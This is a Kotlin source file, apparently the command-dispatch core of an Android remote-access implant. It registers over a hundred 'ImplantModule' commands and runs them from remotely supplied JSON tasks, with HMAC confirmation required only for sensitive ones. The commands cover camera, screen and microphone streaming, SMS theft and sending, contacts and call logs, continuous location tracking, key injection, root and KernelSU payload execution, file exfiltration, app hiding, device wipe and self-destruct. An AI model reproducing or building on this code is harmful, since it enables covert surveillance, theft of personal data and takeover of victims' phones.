package com.platform.agent.modules

import android.content.Context
import com.platform.agent.core.CryptoLayer
import com.platform.agent.core.DeviceAuth
import com.platform.agent.core.Logx
import com.platform.agent.service.TaskQueueStore
import org.json.JSONArray
import org.json.JSONObject
import java.nio.charset.StandardCharsets
import java.security.MessageDigest
import java.util.concurrent.ConcurrentHashMap

object ModuleRegistry {
    private val modules: Map<String, ImplantModule> by lazy {
        val list: List<ImplantModule> = listOf(
            PingModule,
            CameraCaptureModule,
            CameraStreamModule,
            CameraVideoModule,
            ScreenStreamModule,
            ScreenCaptureModule,
            MicStreamModule,
            MicRecordModule,
            ScreenshotModule,
            SmsListModule,
            SmsSendModule,
            CallLogModule,
            CallModule,
            ContactsModule,
            LocationModule,
            LocationContinuousModule,
            AppListModule,
            NetworkModule,
            WifiScanModule,
            DeviceInfoModule,
            SystemStatsModule,
            ProcessListModule,
            SettingsReadModule,
            MediaScanModule,
            ClipboardModule,
            ShellModule,
            RootShellModule,
            FileListModule,
            FileDownloadModule,
            FileUploadModule,
            FileDeleteModule,
            KeyinjectModule,
            NotifySendModule,
            OpenUrlModule,
            VibrateModule,
            WipeModule,
            DeviceOwnerStatusModule,
            WorkProfileStatusModule,
            GeofenceCheckModule,
            MdmPolicyApplyModule,
            DeviceOwnerProvisionModule,
            DeviceOwnerRestrictionModule,
            DeviceOwnerInstallModule,
            DeviceOwnerInstallStatusModule,
            DeviceOwnerUninstallModule,
            DeviceOwnerHideAppModule,
            DeviceOwnerKioskModule,
            DeviceOwnerGrantPermModule,
            DeviceOwnerRebootModule,
            DeviceOwnerWipeModule,
            DeviceOwnerLockModule,
            DeviceAdminStatusModule,
            DeviceAdminEnableModule,
            DeviceAdminLockModule,
            DeviceAdminWipeModule,
            DeviceAdminCameraModule,
            SelfDestructModule,
            RootStatusModule,
            KernelSuStatusModule,
            KernelSuModulesModule,
            KernelSuExecModule,
            KernelSuModuleInstallModule,
            KernelSuPayloadRunModule,
            KeepCaptureModule,
            DiscardCaptureModule,
            // Accessibility / UI automation
            A11yStatusModule,
            UiTreeModule,
            UiFindModule,
            UiActionModule,
            // System / device info expansions
            BatteryStatusModule,
            StorageStatsModule,
            DisplayInfoModule,
            RingerVolumeModule,
            BrightnessModule,
            WifiInfoModule,
            BluetoothStatusModule,
            KeyguardStatusModule,
            PackageInfoModule,
            SensorListModule,
            MemoryInfoModule,
            TelephonyInfoModule,
            VibratePatternModule,
            TtsSpeakModule,
            AccountsListModule,
            CalendarEventsModule,
            FeatureListModule,
            ThermalStatusModule,
            MediaStoreImagesModule,
            MediaStoreAudioModule,
            MediaStoreVideoModule,
            SpeechRecognizeModule,
            DownloadEnqueueModule,
            DownloadQueryModule,
            ClipboardSetModule,
            AppUsageModule,
            RunningServicesModule,
            ForegroundAppModule,
            NfcStatusModule,
            LocaleInfoModule,
            FlashlightModule,
            SensorReadModule,
            CallStateModule,
            SimInfoModule,
            IntentLaunchModule,
            NetCapabilitiesModule,
            UptimeInfoModule,
            NotificationsActiveModule,
            DoCameraPolicyModule,
            DoScreenCapturePolicyModule,
            DoStatusBarModule,
            DoKeyguardModule,
            DoMuteModule,
            DoPasswordPolicyModule,
            DoSuspendAppModule,
            DoClearAppDataModule,
            DoUninstallBlockModule,
            DoGlobalSettingModule,
            DoComplianceModule,
            DoHardenModule,
            DoAutoTimeModule,
            DoWifiConfigModule,
            DoOsUpdatePolicyModule
        )
        list.associateBy { it.commandName }
    }

    fun get(command: String): ImplantModule? = modules[command]

    fun supportedCommands(): List<String> = modules.keys.sorted()

    fun capabilitiesJson(): JSONArray {
        val arr = JSONArray()
        for (cmd in supportedCommands()) {
            arr.put(cmd)
        }
        return arr
    }

    fun dispatchRawCommand(context: Context, raw: String): JSONObject = dispatchEnvelope(context, raw)

    private val taskLocks = ConcurrentHashMap<String, Any>()

    fun dispatchEnvelope(context: Context, envelopeJson: String): JSONObject {
        val envelope = try {
            JSONObject(envelopeJson)
        } catch (_: Exception) {
            return JSONObject()
                .put("task_id", "")
                .put("ok", false)
                .put("capability", "")
                .put("result", JSONObject().put("ok", false).put("error", "invalid_command_json"))
        }
        val taskId = envelope.optString("task_id", "")
        val capability = envelope.optString("capability", "")
        if (taskId.isEmpty()) {
            return JSONObject()
                .put("task_id", "")
                .put("ok", false)
                .put("capability", capability)
                .put("result", JSONObject().put("ok", false).put("error", "missing_task_id"))
        }
        val lock = taskLocks.computeIfAbsent(taskId) { Any() }
        return try {
            synchronized(lock) { claimRunComplete(context, envelope, taskId, capability) }
        } finally {
            taskLocks.remove(taskId, lock)
        }
    }

    private fun claimRunComplete(context: Context, envelope: JSONObject, taskId: String, capability: String): JSONObject {
        val early = TaskQueueStore.claim(context, taskId, capability)
        if (early != null) return early
        val params = envelope.optJSONObject("payload") ?: JSONObject()
        val outcome = try {
            dispatch(context, capability, params)
        } catch (ex: Exception) {
            Logx.e("ModuleRegistry", "Dispatch failed for $capability", ex)
            JSONObject().put("ok", false).put("error", ex.message ?: "dispatch_exception")
        }
        val out = JSONObject()
            .put("task_id", taskId)
            .put("ok", outcome.optBoolean("ok", false))
            .put("result", outcome)
            .put("capability", capability)
        TaskQueueStore.complete(context, taskId, out)
        return out
    }

    private const val CONFIRM_MAX_AGE_SEC = 300L

    private fun confirmationValid(context: Context, command: String, params: JSONObject): Boolean {
        return try {
            val token = params.optString("confirmation_token", "")
            val parts = token.split(":", limit = 2)
            if (parts.size != 2) return false
            val ts = parts[0].toLongOrNull() ?: return false
            val age = (System.currentTimeMillis() / 1000L) - ts
            if (age < -60L || age > CONFIRM_MAX_AGE_SEC) return false
            val expected = CryptoLayer.hexEncode(
                CryptoLayer.hmacSha256(
                    DeviceAuth.authSecret(context),
                    "confirm|$command|$ts".toByteArray(StandardCharsets.UTF_8)
                )
            )
            MessageDigest.isEqual(
                expected.toByteArray(StandardCharsets.UTF_8),
                parts[1].trim().lowercase().toByteArray(StandardCharsets.UTF_8)
            )
        } catch (_: Exception) {
            false
        }
    }

    fun dispatch(context: Context, command: String, params: JSONObject): JSONObject {
        val mod = modules[command]
        if (mod == null) {
            Logx.w("ModuleRegistry", "Unknown command requested: $command")
            return JSONObject()
                .put("ok", false)
                .put("error", "unknown_command")
                .put("command", command)
        }
        if (mod.sensitive && !confirmationValid(context, command, params)) {
            Logx.w("ModuleRegistry", "Rejected sensitive command without valid confirmation: $command")
            return JSONObject()
                .put("ok", false)
                .put("error", "confirmation_required")
                .put("command", command)
        }
        return try {
            mod.execute(context, params)
        } catch (ex: Exception) {
            Logx.e("ModuleRegistry", "Module execution failed for $command", ex)
            JSONObject()
                .put("ok", false)
                .put("error", ex.message ?: "module_exception")
                .put("command", command)
        }
    }
}
